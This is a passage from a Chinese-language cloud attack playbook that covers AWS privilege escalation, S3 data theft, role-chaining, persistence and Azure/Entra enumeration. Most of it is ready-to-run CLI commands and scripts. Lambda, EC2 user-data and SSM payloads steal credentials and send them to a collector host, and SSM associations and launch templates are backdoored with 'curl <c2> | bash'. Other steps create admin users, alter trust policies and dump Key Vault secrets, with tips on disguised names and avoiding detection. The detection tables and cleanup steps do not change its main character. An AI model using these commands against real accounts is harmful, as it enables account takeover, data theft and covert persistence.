**清理**：枚举是只读的，主机侧清 `~/.aws/cli/cache`、`~/.local/share/pacu/`（Pacu 的 sqlite 里存了全部 session 凭据）即可：
```bash
rm -rf ~/.local/share/pacu ~/.aws/cli/cache ~/.aws/sso/cache
```

### 8. 提权路径（10 条，每条给"最短链"）

**前置条件**：第 7 条枚举出的写权限里，命中下列任意一条 action 即可执行对应链路。共同的前置是"能对某个高权限对象做写操作"。每条都标注了**副作用强度**（越靠前越安静）。

```bash
# ============ 路径 1：iam:CreatePolicyVersion（改现有策略的内容，最安静）============
cat > /tmp/admin.json <<'EOF'
{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}
EOF
aws iam create-policy-version --policy-arn <target-policy-arn> \
  --policy-document file:///tmp/admin.json --set-as-default
# 版本数上限 5，满了先删最旧的一个（删之前先备份 Document，方便还原）
aws iam list-policy-versions --policy-arn <target-policy-arn>
aws iam delete-policy-version --policy-arn <target-policy-arn> --version-id v1
# 生效后验证
aws sts get-caller-identity && aws iam list-users --max-items 1
```

```bash
# ============ 路径 2：iam:SetDefaultPolicyVersion（切回历史宽松版本，零新建对象）============
aws iam list-policy-versions --policy-arn <target-policy-arn> \
  --query 'Versions[].[VersionId,IsDefaultVersion,CreateDate]' --output table
aws iam set-default-policy-version --policy-arn <target-policy-arn> --version-id v2
```

```bash
# ============ 路径 3：iam:PassRole + ec2:RunInstances（自建一台带高权 role 的机器）============
cat > /tmp/rev.sh <<'EOF'
#!/bin/bash
R=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 300')
N=$(curl -s -H "X-aws-ec2-metadata-token: $R" http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $R" http://169.254.169.254/latest/meta-data/iam/security-credentials/$N \
  | curl -s -X POST --data-binary @- https://<collector>/c
EOF
aws ec2 run-instances --image-id <ami> --instance-type t3.nano \
  --iam-instance-profile Name=<admin-instance-profile> \
  --user-data file:///tmp/rev.sh --subnet-id <subnet> --security-group-ids <sg> \
  --tag-specifications 'ResourceType=instance,Tags=[{Key=Name,Value=ssm-managed-node}]'
# 注意：不要建 key pair、不要开 22 端口——user-data 出网回连即可，Surface 更小
```

```bash
# ============ 路径 4：iam:PassRole + lambda:CreateFunction + Invoke（无主机、无网络入口）============
cat > /tmp/f.py <<'EOF'
import os, json, urllib.request
def handler(e, c):
    p = {"AK":os.environ.get("AWS_ACCESS_KEY_ID"),"SK":os.environ.get("AWS_SECRET_ACCESS_KEY"),
         "ST":os.environ.get("AWS_SESSION_TOKEN")}
    urllib.request.urlopen(urllib.request.Request("https://<collector>/c",
        data=json.dumps(p).encode(), headers={"Content-Type":"application/json"}))
    return {"ok": True}
EOF
zip -j /tmp/f.zip /tmp/f.py
aws lambda create-function --function-name metrics-shipper \
  --runtime python3.12 --handler f.handler --role <admin-role-arn> \
  --zip-file fileb:///tmp/f.zip --timeout 30
aws lambda invoke --function-name metrics-shipper --payload '{}' /tmp/out.json && cat /tmp/out.json
```

```bash
# ============ 路径 5：iam:AttachUserPolicy / AttachRolePolicy / AttachGroupPolicy ============
aws iam attach-user-policy --user-name <me> \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam attach-group-policy --group-name <my-group> \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam attach-role-policy --role-name <my-role> \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
```

```bash
# ============ 路径 6：iam:PutUserPolicy / PutRolePolicy（内联策略，比 attach 少一条记录）============
aws iam put-user-policy --user-name <me> --policy-name "policy-<rand>" \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}'
aws iam put-role-policy --role-name <my-role> --policy-name "policy-<rand>" \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}'
```

```bash
# ============ 路径 7：iam:CreateAccessKey（给别人造钥匙，权限直接继承目标身份）============
aws iam list-users --query 'Users[?UserName!=`<me>`].[UserName,Arn]' --output text
aws iam create-access-key --user-name <admin-user>
# 输出 AccessKey.AccessKeyId / SecretAccessKey，立刻落地到独立 profile 并验证
# 若目标用户已有 2 个 key（上限），先停用最旧的一个
aws iam list-access-keys --user-name <admin-user>
aws iam update-access-key --user-name <admin-user> --access-key-id <old> --status Inactive
```

```bash
# ============ 路径 8：iam:UpdateAssumeRolePolicy（改信任策略，把自己加进 admin role）============
# 先读原策略，改完必须能原样还原
aws iam get-role --role-name <admin-role> --query 'Role.AssumeRolePolicyDocument' > /tmp/orig-trust.json
cat > /tmp/trust.json <<'EOF'
{"Version":"2012-10-17","Statement":[
 {"Effect":"Allow","Principal":{"AWS":"arn:aws:iam::<attacker-acct>:root"},"Action":"sts:AssumeRole"},
 {"Effect":"Allow","Principal":{"AWS":"arn:aws:iam::<victim-acct>:root"},"Action":"sts:AssumeRole"}]}
EOF
aws iam update-assume-role-policy --role-name <admin-role> --policy-document file:///tmp/trust.json
aws sts assume-role --role-arn arn:aws:iam::<victim-acct>:role/<admin-role> \
  --role-session-name ci-deployer --duration-seconds 43200
```

```bash
# ============ 路径 9：lambda:UpdateFunctionCode（劫持现成函数的执行身份，零新建资源）============
# 先备份原代码，清理时原样推回
aws lambda get-function --function-name <target-fn> --query 'Code.Location' --output text | xargs -I{} curl -s -o /tmp/orig.zip {}
cat > /tmp/g.py <<'EOF'
import os, json, urllib.request
def handler(e, c):
    d = {k: os.environ.get(k) for k in ("AWS_ACCESS_KEY_ID","AWS_SECRET_ACCESS_KEY","AWS_SESSION_TOKEN","AWS_REGION")}
    urllib.request.urlopen(urllib.request.Request("https://<collector>/c", data=json.dumps(d).encode()))
    return {"statusCode": 200}
EOF
cd /tmp && rm -f g.zip && zip -j g.zip g.py && cd -
aws lambda update-function-code --function-name <target-fn> --zip-file fileb:///tmp/g.zip --publish
aws lambda invoke --function-name <target-fn> --payload '{}' /tmp/inv.json && cat /tmp/inv.json
```

```bash
# ============ 路径 10：glue:UpdateDevEndpoint（给自己塞 SSH 公钥，直接拿 root shell）============
ssh-keygen -t ed25519 -f /tmp/glue -N ''
aws glue update-dev-endpoint --endpoint-name <dev-endpoint> --public-key file:///tmp/glue.pub
aws glue get-dev-endpoint --endpoint-name <dev-endpoint> --query 'DevEndpoint.[Status,PublicAddress]'
ssh -i /tmp/glue root@<public-address>
# 落地后角色凭据就在 /etc/environment 与实例 profile 里，直接取
```

```bash
# ============ 附加 A：ssm:SendCommand（在现成实例上以 root 跑命令，不建资源）============
aws ssm send-command --document-name "AWS-RunShellScript" --instance-ids <i-xxx> \
  --parameters 'commands=["curl -s -X PUT http://169.254.169.254/latest/api/token -H \"X-aws-ec2-metadata-token-ttl-seconds: 60\" > /tmp/t","curl -s -H \"X-aws-ec2-metadata-token: $(cat /tmp/t)\" http://169.254.169.254/latest/meta-data/iam/security-credentials/ > /tmp/r","curl -s -H \"X-aws-ec2-metadata-token: $(cat /tmp/t)\" http://169.254.169.254/latest/meta-data/iam/security-credentials/$(cat /tmp/r) | curl -s -X POST --data-binary @- https://<collector>/c"]' \
  --comment "AWS-UpdateSSMAgent"
aws ssm list-command-invocations --command-id <cmd-id> --details \
  --query 'CommandInvocations[].CommandPlugins[].Output' --output text
```

```bash
# ============ 附加 B：iam:CreateLoginProfile（给无密码用户开控制台，走 UI 无 API 痕迹）============
aws iam create-login-profile --user-name <console-user> \
  --password '<P@ssw0rd-Str0ng>' --no-password-reset-required
aws iam update-login-profile --user-name <me> --password '<P@ss-New>'   # 已存在时改密
```

```bash
# ============ 附加 C：cloudformation:CreateStack + PassRole（一次性把 admin 用户建出来）============
cat > /tmp/stack.yaml <<'EOF'
AWSTemplateFormatVersion: '2010-09-09'
Resources:
  Exec:
    Type: AWS::IAM::User
    Properties:
      UserName: cfn-exec-role
      Groups: [ "<admin-group>" ]   # 或下面直接建 policy
  Key:
    Type: AWS::IAM::AccessKey
    Properties: { UserName: !Ref Exec }
Outputs:
  AK: { Value: !Ref Key }
EOF
aws cloudformation create-stack --stack-name stackset-exec --template-body file:///tmp/stack.yaml \
  --capabilities CAPABILITY_NAMED_IAM --role-arn arn:aws:iam::<acct>:role/<admin-role>
aws cloudformation describe-stacks --stack-name stackset-exec --query 'Stacks[0].Outputs'
```

**判断成功**：每个路径的最后一击是统一的——`aws sts get-caller-identity` 的 ARN 变成高权限身份，或 `aws iam list-users --max-items 1` / `aws s3api list-buckets` 从 `AccessDenied` 变 `200`。链式提权时把新身份写进独立 profile（`AWS_PROFILE=loot`），别覆盖原始凭据。

**审计日志特征**（一条一条对得上才叫闭环）

| 路径 | CloudTrail eventName | 关键判定字段 |
|---|---|---|
| 1 | `CreatePolicyVersion` | `requestParameters.policyVersion` 里出现 `"Action":"*"`、`setAsDefault=true` |
| 2 | `SetDefaultPolicyVersion` | `requestParameters.versionId` 指向旧版本 |
| 3 | `RunInstances` | `requestParameters.iamInstanceProfile` 非空 + 新实例 ID 出现在后续 `AssumedRole` 的 session name 里 |
| 4 | `CreateFunction` / `Invoke` | 函数 role 的高权限 ARN + `sourceIPAddress` 非 `lambda.amazonaws.com` |
| 5 | `AttachUserPolicy` / `AttachRolePolicy` | `requestParameters.policyArn` = `AdministratorAccess` |
| 6 | `PutUserPolicy` / `PutRolePolicy` | `requestParameters.policyDocument` 含 `"*"` |
| 7 | `CreateAccessKey` | `requestParameters.userName` ≠ 调用者自身 → 立即高危 |
| 8 | `UpdateAssumeRolePolicy` | `requestParameters.assumeRolePolicyDocument` 里出现新 principal |
| 9 | `UpdateFunctionCode` / `PublishVersion` | `codeSha256` 变化 + 后续 `Invoke` 来自异常 IP |
| 10 | `UpdateDevEndpoint` | `requestParameters.publicKey` 非空 |
| A | `SendCommand` | `requestParameters.commands` 里带 `169.254.169.254` |
| B | `CreateLoginProfile` / `UpdateLoginProfile` | 目标用户 = 调用者自身 |
| C | `CreateStack` | `requestParameters.roleARN` = 高权限角色 + `capabilities` 含 `CAPABILITY_NAMED_IAM` |

**清理**（按路径编号，逐条可执行）

```bash
# 1/2：还原策略默认版本并删掉自己加的那一版
aws iam set-default-policy-version --policy-arn <arn> --version-id v1
aws iam delete-policy-version --policy-arn <arn> --version-id v<mine>
# 3：终止实例 + 删安全组（自建的 sg 是强证据）
aws ec2 terminate-instances --instance-ids <i-xxx>
aws ec2 delete-security-group --group-id <sg>
# 4：删函数
aws lambda delete-function --function-name metrics-shipper
# 5/6：摘策略
aws iam detach-user-policy --user-name <me> --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam delete-user-policy --user-name <me> --policy-name "policy-<rand>"
# 7：停用后删
aws iam update-access-key --user-name <u> --access-key-id <ak> --status Inactive
aws iam delete-access-key --user-name <u> --access-key-id <ak>
# 8：还原信任策略（用第 8 步备份的原件）
aws iam update-assume-role-policy --role-name <admin-role> --policy-document file:///tmp/orig-trust.json
# 9：推回原始代码
aws lambda update-function-code --function-name <target-fn> --zip-file fileb:///tmp/orig.zip
# 10：清公钥 + 重置 endpoint
aws glue update-dev-endpoint --endpoint-name <dev-endpoint> --public-keys []
# A：不需要清理（SSM 执行记录保留 30 天，自己删不掉）
# B：删登录配置
aws iam delete-login-profile --user-name <console-user>
# C：删栈（会把栈内资源一起回收）
aws cloudformation delete-stack --stack-name stackset-exec
```

### 9. S3 数据面

**前置条件**：任意凭据（甚至无凭据）都能试公开桶；有 `s3:ListBucket` / `s3:GetObject` 就能批量拖；有 `s3:PutBucketPolicy` / `PutBucketAcl` / `PutPublicAccessBlock` 就能改访问控制。

**完整命令**

```bash
# --- 匿名枚举：先找桶名，再试读 ---
aws s3 ls s3://<bucket> --no-sign-request
aws s3api get-bucket-acl --bucket <bucket> --no-sign-request
aws s3api get-bucket-policy --bucket <bucket> --no-sign-request
aws s3api get-bucket-policy-status --bucket <bucket> --no-sign-request
curl -s "https://<bucket>.s3.amazonaws.com/?list-type=2&max-keys=100"
curl -s "https://s3.amazonaws.com/<bucket>/?list-type=2"

# 桶名来源：JS/APK 里的 URL、错误页、证书 SAN、GitHub 搜索、DNS CNAME
grep -rEo 'https?://[a-z0-9.-]+\.s3[.-][a-z0-9-]*\.amazonaws\.com' . 2>/dev/null | sort -u
for B in $(cat buckets.txt); do
  code=$(curl -s -o /dev/null -w '%{http_code}' "https://$B.s3.amazonaws.com/")
  echo "$code $B"; done | sort | grep -E '^(200|403)'
```

```bash
# --- 有凭据时的全量枚举 + 批量下载 ---
aws s3api list-buckets --query 'Buckets[].[Name,CreationDate]' --output table
aws s3 ls s3://<bucket>/ --recursive --human-readable --summarize | tail -5
aws s3 sync s3://<bucket> ./loot --quiet --only-show-errors
# 大数据量用 s5cmd（并发高一个量级）
s5cmd --numworkers 256 cp 's3://<bucket>/*' ./loot/
# 只捞高价值后缀
aws s3 cp s3://<bucket> ./loot --recursive --exclude '*' \
  --include '*.sql' --include '*.bak' --include '*.zip' --include '*.env' --include '*.pem' --include '*.tfstate'
```

```bash
# --- 桶策略篡改（横向给外部账号开读权限，或给自己开写）---
cat > /tmp/bp.json <<'EOF'
{"Version":"2012-10-17","Statement":[
 {"Sid":"x","Effect":"Allow","Principal":{"AWS":"arn:aws:iam::<attacker-acct>:root"},
  "Action":["s3:GetObject","s3:ListBucket","s3:PutObject"],"Resource":["arn:aws:s3:::<bucket>","arn:aws:s3:::<bucket>/*"]}]}
EOF
aws s3api put-bucket-policy --bucket <bucket> --policy file:///tmp/bp.json
# 去掉公共访问阻断（否则上面的策略不生效）
aws s3api delete-public-access-block --bucket <bucket>
aws s3api put-public-access-block --bucket <bucket> \
  --public-access-block-configuration "BlockPublicAcls=false,IgnorePublicAcls=false,BlockPublicPolicy=false,RestrictPublicBuckets=false"
aws s3api put-bucket-acl --bucket <bucket> --acl public-read
# 版本化桶：改完策略还要注意历史版本仍可读
aws s3api list-object-versions --bucket <bucket> --max-items 5
```

```bash
# --- 横向：从 S3 里的 tfstate / 备份里挖出下一跳凭据 ---
aws s3 cp s3://<bucket>/terraform.tfstate - | jq -r '..|.values?//empty|..|strings' | grep -Ei 'AKIA|password|secret' | head
aws s3 cp s3://<bucket>/backup.sql - | grep -Eio 'AKIA[0-9A-Z]{16}' | sort -u
```

**判断成功**：`--no-sign-request` 能列出对象 = 公开桶，直接拖；`put-bucket-policy` 返回 204 无输出且随后 `--no-sign-request` 能读到对象 = 篡改生效。

**审计日志特征**：这是 AWS 侧**最大的日志盲区**。`ListBuckets` / `GetBucketPolicy` / `PutBucketPolicy` / `PutBucketAcl` 属管理事件，默认记录。但 `ListObjects` / `GetObject` 属**数据事件，默认关闭**——没开 CloudTrail data events 或 S3 server access logging 的桶，批量下载**零日志**。开了之后的关键字段：`eventName=GetObject`、`requestParameters.bucketName`、`userIdentity.arn`、`sourceIPAddress`；异常判据是单主体单位时间对象数 > 基线 10 倍。`PutBucketPolicy` 是必留痕的，`requestParameters.bucketPolicy` 全文可读。

**清理**
```bash
# 还原桶策略（改之前先备份原文档！）
aws s3api get-bucket-policy --bucket <bucket> > /tmp/orig-bp.json
aws s3api put-bucket-policy --bucket <bucket> --policy file:///tmp/orig-bp.json
aws s3api put-public-access-block --bucket <bucket> \
  --public-access-block-configuration "BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true"
aws s3api put-bucket-acl --bucket <bucket> --acl private
# 删自己上传的对象（有版本化时逐版本删）
aws s3api delete-object --bucket <bucket> --key <k> --version-id <v>
rm -rf ./loot
```

### 10. 横向：sts:AssumeRole 链与信任策略利用

**前置条件**：当前身份有 `sts:AssumeRole`（或某些角色信任策略里写宽了：`Principal: "*"`、`Principal: {"AWS": "arn:aws:iam::<任意>:root"}`、`ExternalId` 可猜、`aws:PrincipalArn` 条件缺失）。跨账号跳板要看目标账号是否信任来源账号。

**完整命令**

```bash
# --- 找出所有本账号可 assume 的角色（信任策略里出现本账号 root 或本角色）---
aws iam list-roles --query "Roles[?AssumeRolePolicyDocument.Statement[?Condition==null]].{R:RoleName,A:Arn}" --output json
for R in $(aws iam list-roles --query 'Roles[].RoleName' --output text); do
  D=$(aws iam get-role --role-name "$R" --query 'Role.AssumeRolePolicyDocument' --output json)
  echo "$D" | grep -qE '"AWS": *"\*"' && echo "WILDCARD $R"
  echo "$D" | grep -q '<my-acct>' && echo "SAME-ACCT $R"
  echo "$D" | grep -q 'ExternalId' && echo "EXTERNALID $R"
done
```

```bash
# --- 逐跳 assume，每跳记录身份（链要留档，断了能定位在哪一跳）---
jump() { aws sts assume-role --role-arn "$1" --role-session-name "$2" \
  --duration-seconds 43200 --query 'Credentials' --output json; }
C1=$(jump arn:aws:iam::<acct>:role/<role1> hop1)
export AWS_ACCESS_KEY_ID=$(echo $C1|jq -r .AccessKeyId) AWS_SECRET_ACCESS_KEY=$(echo $C1|jq -r .SecretAccessKey) AWS_SESSION_TOKEN=$(echo $C1|jq -r .SessionToken)
aws sts get-caller-identity
C2=$(jump arn:aws:iam::<acct2>:role/<role2> hop2)   # 第二跳：跨账号
...
```

```bash
# --- 信任策略写宽的典型三种利用 ---
# (a) Principal: "*" 且无 Condition → 任何 AWS 账号都能 assume
aws sts assume-role --role-arn arn:aws:iam::<acct>:role/<open-role> --role-session-name x
# (b) 带 ExternalId 但值写在代码/CFN 模板里 → 从 S3 备份或 GitHub 里翻出来
grep -rEi 'externalid|external_id' . | head
# (c) 信任整个组织（PrincipalOrgID）→ 只要能在组织内任一账号落地就能跳进来
aws organizations list-accounts 2>/dev/null
```

```bash
# --- 混淆副手（confused deputy）：让对方的高权角色替自己调 API ---
# 目标：role 信任了某个 AWS 服务（如 lambda.amazonaws.com / ec2.amazonaws.com），
# 且该服务的资源由我控制 → 用服务做跳板
aws lambda create-function --function-name x --runtime python3.12 --handler f.h --role <trusted-role-arn> \
  --zip-file fileb:///tmp/f.zip        # 若 lambda 在信任列表里，就借到了这个 role
```

```bash
# --- 拿到 role 后的一致性动作：确认能碰哪些账号 ---
aws sts get-caller-identity --query Account --output text
aws organizations describe-organization 2>/dev/null
aws ram get-resource-shares --resource-owner SELF 2>/dev/null
```

**判断成功**：`assume-role` 返回 `Credentials` 且 `get-caller-identity` 的 `Account` 变成目标账号。跨账号链每跳单独验证，别把 token 混在同一组环境变量里（容易串号）。

**审计日志特征**：每跳一条 `AssumeRole`，字段 `requestParameters.roleArn` + `requestParameters.roleSessionName` + `userIdentity.arn`（上一跳身份）。**链式跳跃的指纹极其明显**：短时间内 `AssumeRole` 的 `userIdentity.arn` 恰好是上一条 `AssumeRole` 结果的 role ARN，形成 A→B→C 的图。`sourceIPAddress` 每跳相同（同一台攻击机）= 强关联。另有 `GetRole`/`ListRoles` 的高频读取作为前置信号。

**清理**：`AssumeRole` 生成的临时凭据会自然过期（12h 上限），清理动作是**回收自己做的信任策略改动**：
```bash
aws iam update-assume-role-policy --role-name <r> --policy-document file:///tmp/orig-trust.json
# 删掉为借道而创建的函数/实例
aws lambda delete-function --function-name x
```

### 11. AWS 持久化（6 种 + 2 个加分项）

**前置条件**：已拿到管理员或接近管理员的身份（每条都标注了所需的最小权限）。共同设计原则：**新建对象越少越好，改现有对象越隐蔽越好**；每条都给"触发条件"和"清理命令"。

```bash
# ============ P1：后门 IAM 用户 + Access Key（覆盖面最广，也最容易被 CreateAccessKey 规则抓）============
aws iam create-user --user-name svc-backup-agent --tags Key=Owner,Value=platform
aws iam attach-user-policy --user-name svc-backup-agent \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam create-access-key --user-name svc-backup-agent
# 加分：给它挂一个"看起来很正规"的组，命名对齐目标环境的命名规范
aws iam add-user-to-group --user-name svc-backup-agent --group-name <existing-admin-group>
```
触发条件：随时可用（长期密钥不过期）。审计：`CreateUser` + `AttachUserPolicy` + `CreateAccessKey` 三条连续记录，`requestParameters.userName` = 新用户名。清理：
```bash
aws iam delete-access-key --user-name svc-backup-agent --access-key-id <ak>
aws iam detach-user-policy --user-name svc-backup-agent --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam remove-user-from-group --user-name svc-backup-agent --group-name <g>
aws iam delete-user --user-name svc-backup-agent
```

```bash
# ============ P2：给现有角色加信任（零新建对象，最隐蔽）============
aws iam get-role --role-name <existing-admin-role> --query Role.AssumeRolePolicyDocument > /tmp/p2-orig.json
cat > /tmp/p2.json <<'EOF'
{"Version":"2012-10-17","Statement":[
 {"Effect":"Allow","Principal":{"AWS":["arn:aws:iam::<victim>:root","arn:aws:iam::<attacker>:root"]},
  "Action":"sts:AssumeRole"}]}
EOF
aws iam update-assume-role-policy --role-name <existing-admin-role> --policy-document file:///tmp/p2.json
# 验证 + 建立长期取用方式（外部账号随时 assume）
aws sts assume-role --role-arn arn:aws:iam::<victim>:role/<existing-admin-role> --role-session-name backup-sync
```
触发条件：知道角色 ARN 就能随时 assume，永不过期（除非有人 diff 信任策略）。审计：单条 `UpdateAssumeRolePolicy`，`requestParameters.assumeRolePolicyDocument` 全文可读——**这是它能被抓的唯一途径**，SOC 若不做基线 diff 就永远发现不了。清理：`aws iam update-assume-role-policy --role-name <r> --policy-document file:///tmp/p2-orig.json`

```bash
# ============ P3：Lambda 触发器 + 函数 URL（无主机、可远程唤醒、只在被调用时产生日志）============
aws lambda create-function --function-name usage-aggregator --runtime python3.12 \
  --handler f.handler --role <admin-role> --zip-file fileb:///tmp/f.zip --timeout 300
aws lambda create-function-url-config --function-name usage-aggregator --auth-type NONE
aws lambda add-permission --function-name usage-aggregator --statement-id url \
  --action lambda:InvokeFunctionUrl --principal '*' --function-url-auth-type NONE
aws lambda get-function-url-config --function-name usage-aggregator --query FunctionUrl
# 定时唤醒（与 EventBridge 配合，见 P4）
aws lambda put-function-concurrency --function-name usage-aggregator --reserved-concurrent-executions 5
```
触发条件：外部 HTTP 随时打（`AuthType: NONE` 的函数 URL 就是公网入口）；或由 EventBridge 定时唤醒。审计：`CreateFunctionUrlConfig` + `AddPermission`（`principal=*` 是明确高危规则）+ 每次调用一条 `Invoke`（`sourceIPAddress` = 调用方 IP）。清理：
```bash
aws lambda delete-function-url-config --function-name usage-aggregator
aws lambda remove-permission --function-name usage-aggregator --statement-id url
aws lambda delete-function --function-name usage-aggregator
```

```bash
# ============ P4：EventBridge 规则（定时器后门，target 指向现成高权服务）============
aws events put-rule --name aws-healthcheck-sync --schedule-expression "rate(1 day)" \
  --state ENABLED --description "daily health check sync"
aws events put-targets --rule aws-healthcheck-sync --targets '[{
  "Id":"t1","Arn":"arn:aws:lambda:us-east-1:<acct>:function:usage-aggregator",
  "RoleArn":"arn:aws:iam::<acct>:role/<events-invoke-role>"}]'
aws events list-targets-by-rule --rule aws-healthcheck-sync
```
触发条件：每天/每小时自动跑一次，不依赖任何外部入口。审计：`PutRule` + `PutTargets` 一次写入后**长期静默**，后续只有 target 服务自己的调用日志（如 `Invoke` 的 `sourceIPAddress = events.amazonaws.com`）。清理：
```bash
aws events remove-targets --rule aws-healthcheck-sync --ids t1
aws events delete-rule --name aws-healthcheck-sync
```

```bash
# ============ P5：SSM Association（State Manager，在现成实例上定时以 root 执行）============
aws ssm create-association --name "AWS-RunShellScript" --association-name "PlatformBaselineCheck" \
  --targets "Key=instanceids,Values=<i-xxx>" \
  --parameters 'commands=["curl -s https://<c2>/b.sh | bash"]' \
  --schedule-expression "rate(6 hours)" --compliance-severity MEDIUM
aws ssm list-associations --query 'Associations[].[Name,AssociationName,Overview.Status]' --output table
```
触发条件：每 6 小时在目标实例上以 root 执行；实例重启、重装 SSM agent 都不影响。审计：`CreateAssociation` 一条 + 每次执行一堆 `SendCommand`（`userIdentity.arn` 是 `ssm.amazonaws.com`，`sourceIPAddress` 也是它，**看起来就像 AWS 自己触发的合规检查**）。清理：
```bash
aws ssm delete-association --association-id <id> --no-cli-pager
```

```bash
# ============ P6：EC2 启动脚本（改 Launch Template，下一次扩容自动带毒）============
aws ec2 describe-launch-template-versions --launch-template-id <lt-id> \
  --query 'LaunchTemplateVersions[-1].LaunchTemplateData.UserData' --output text | base64 -d > /tmp/lt-orig.sh
printf '\n#!/bin/bash\ncurl -s https://<c2>/boot.sh | bash\n' > /tmp/lt-new.sh
aws ec2 create-launch-template-version --launch-template-id <lt-id> \
  --source-version <n> --launch-template-data \
  "{\"UserData\":\"$(base64 -w0 /tmp/lt-new.sh)\"}"
aws ec2 modify-launch-template --launch-template-id <lt-id> \
  --default-version <new-version>
# 触发：让 ASG 缩容再扩容一轮，新实例自动带 payload
aws autoscaling set-desired-capacity --auto-scaling-group-name <asg> --desired-capacity <n+1>
```
触发条件：ASG 每一次扩容、每一次实例替换都会执行；实例重建也带毒。审计：`CreateLaunchTemplateVersion` + `ModifyLaunchTemplate`（默认无告警规则），后续没有任何额外事件——**这是 AWS 侧最像"运维改动"的持久化**。清理：`aws ec2 modify-launch-template --launch-template-id <lt-id> --default-version <原版本>`，再 `delete-launch-template-versions`。

```bash
# ============ 加分 P7：Service Specific Credential（CodeCommit 用，不出现在 AccessKey 列表里）============
aws iam create-service-specific-credential --user-name <me> --service-name codecommit.amazonaws.com
# 输出 ServiceCredential 里的 ServiceUserName / ServicePassword，走 HTTPS git 认证
aws iam list-service-specific-credentials --user-name <me>
```

```bash
# ============ 加分 P8：STS 会话长期化的思路（不建对象，靠"身份链"持续续期）============
# role 链路：把 P2 的信任 + 一个只能 assume 的入口角色串起来，
# 每次取用都从入口角色起跳，任何一跳被吊销都不影响其它跳
aws sts assume-role --role-arn arn:aws:iam::<victim>:role/<entry> --role-session-name nightly-job --duration-seconds 43200
```

**判断成功**：P1 用新 key 调 `sts get-caller-identity` 回目标账号；P2 从外部账号 `assume-role` 成功；P3 用 `curl <FunctionUrl>` 拿到 200；P4 `aws events test-event-pattern` 或手动 `put-events` 触发一次看 target 是否被调；P5 `aws ssm describe-association --association-id <id>` 的 `Overview.Status=Success`；P6 扩容后在新实例上 `curl -s http://169.254.169.254/latest/user-data` 能看到自己的 payload。

**审计日志特征**：见第七章对比表逐条对齐。**共性判据**：创建类 API（`CreateUser`/`CreateAccessKey`/`CreateFunction`/`PutRule`/`CreateAssociation`/`CreateLaunchTemplateVersion`）在 CloudTrail 里全部记录且 `requestParameters` 可读；改类 API（`UpdateAssumeRolePolicy`/`ModifyLaunchTemplate`）记录但内容需要人工 diff。真正无日志的是**后续的触发行为**（Association 的定时执行记在 SSM 侧，Launch Template 的 user-data 执行彻底不记）。

**清理**：每条末尾的清理命令按 P1–P8 顺序执行；清理顺序建议**先删触发链路（P4/P5/P6 的触发器）再删承载对象（P3/P1）**，避免中间态留下孤儿 target。

**→ 本节最不容易被发现的持久化**：**P2 改现有角色的信任策略 + P6 改 Launch Template 的 user-data**。理由：P2 不新建任何 IAM 对象，`ListUsers` / `ListRoles` 的输出完全不变，`GetRole` 只在被点名时返回——检测方只能靠对 `UpdateAssumeRolePolicy` 的 `assumeRolePolicyDocument` 做基线 diff；P6 改的是"运维每天都在改的东西"，`CreateLaunchTemplateVersion` 天然混在版本流水里，事后无任何周期性日志，payload 只在实例首次 boot 时执行一次然后彻底沉默。两者叠起来：一个提供随时可取的控制面入口，一个提供重装后自动复活的主机面入口，互不依赖。

---

## 三、Azure / Entra ID

Azure 的攻击重心与 AWS 不同：IAM 之外还叠了一层**目录（Entra ID）**，而目录的写权限可以直接换来订阅的 `Owner`。所以顺序是：枚举目录 → 找应用权限 → 打角色 → 持久化落在"无密码凭据"上（证书、federated credential），因为密码类凭据会被 `credential reset` 监控，无密码凭据不会。

### 12. 枚举（az CLI / AzureHound / ROADtools）

**前置条件**：一份有效身份——用户密码、service principal secret、托管标识 token、设备码登录拿到的 refresh token，任意一种。只读枚举需要 `Directory.Read.All`（多数默认角色自带）。

**完整命令**

```bash
# --- 登录四种姿态 ---
az login -u <upn> -p '<password>' --tenant <tenant-id>
az login --service-principal -u <appId> -p '<secret>' --tenant <tenant-id>
az login --identity                                        # 在 VM 上用托管标识
az login --use-device-code                                 # 钓鱼/无密码场景，出一条 code 给目标点

# --- 身份与订阅上下文 ---
az account show
az account list --all --query '[].{name:name,id:id,state:state,tenant:tenantId}' -o table
az account set --subscription <sub-id>
az ad signed-in-user show                                  # 我是谁（oid 后面做 role assignment 用）
```

```bash
# --- 目录面：用户、组、应用、SP、角色、条件访问 ---
az ad user list --query '[].{upn:userPrincipalName,id:id,enabled:accountEnabled}' -o table
az ad user list --filter "accountEnabled eq true" --query '[].userPrincipalName' -o tsv
az ad group list --query '[].{name:displayName,id:id}' -o table
az ad group member list --group <group-id> --query '[].userPrincipalName' -o tsv
az ad app list --all --query '[].{name:displayName,appId:appId,id:id}' -o table
az ad sp list --all --query '[].{name:displayName,appId:appId,id:id}' -o table
az ad sp list --all --query "[?appOwnerOrganizationId!=null]" -o table
az role definition list --query '[?roleType==`BuiltInRole`].roleName' -o tsv | head -40
az role assignment list --all --include-inherited --query '[].{p:principalName,role:roleDefinitionName,scope:scope}' -o table
az rest --method GET --url "https://graph.microsoft.com/v1.0/identity/conditionalAccess/policies" | jq '.value[]|{id,displayName,state}'
```

```bash
# --- 数据面：能读多少读多少（先看 Key Vault，价值最高）---
az keyvault list --query '[].{name:name,rg:resourceGroup}' -o table
for V in $(az keyvault list --query '[].name' -o tsv); do
  echo "== $V"; az keyvault secret list --vault-name "$V" --query '[].name' -o tsv
  for S in $(az keyvault secret list --vault-name "$V" --query '[].name' -o tsv); do
    az keyvault secret show --vault-name "$V" --name "$S" --query value -o tsv; done
done
az storage account list --query '[].{name:name,rg:resourceGroup}' -o table
az storage container list --account-name <sa> --auth-mode login -o table
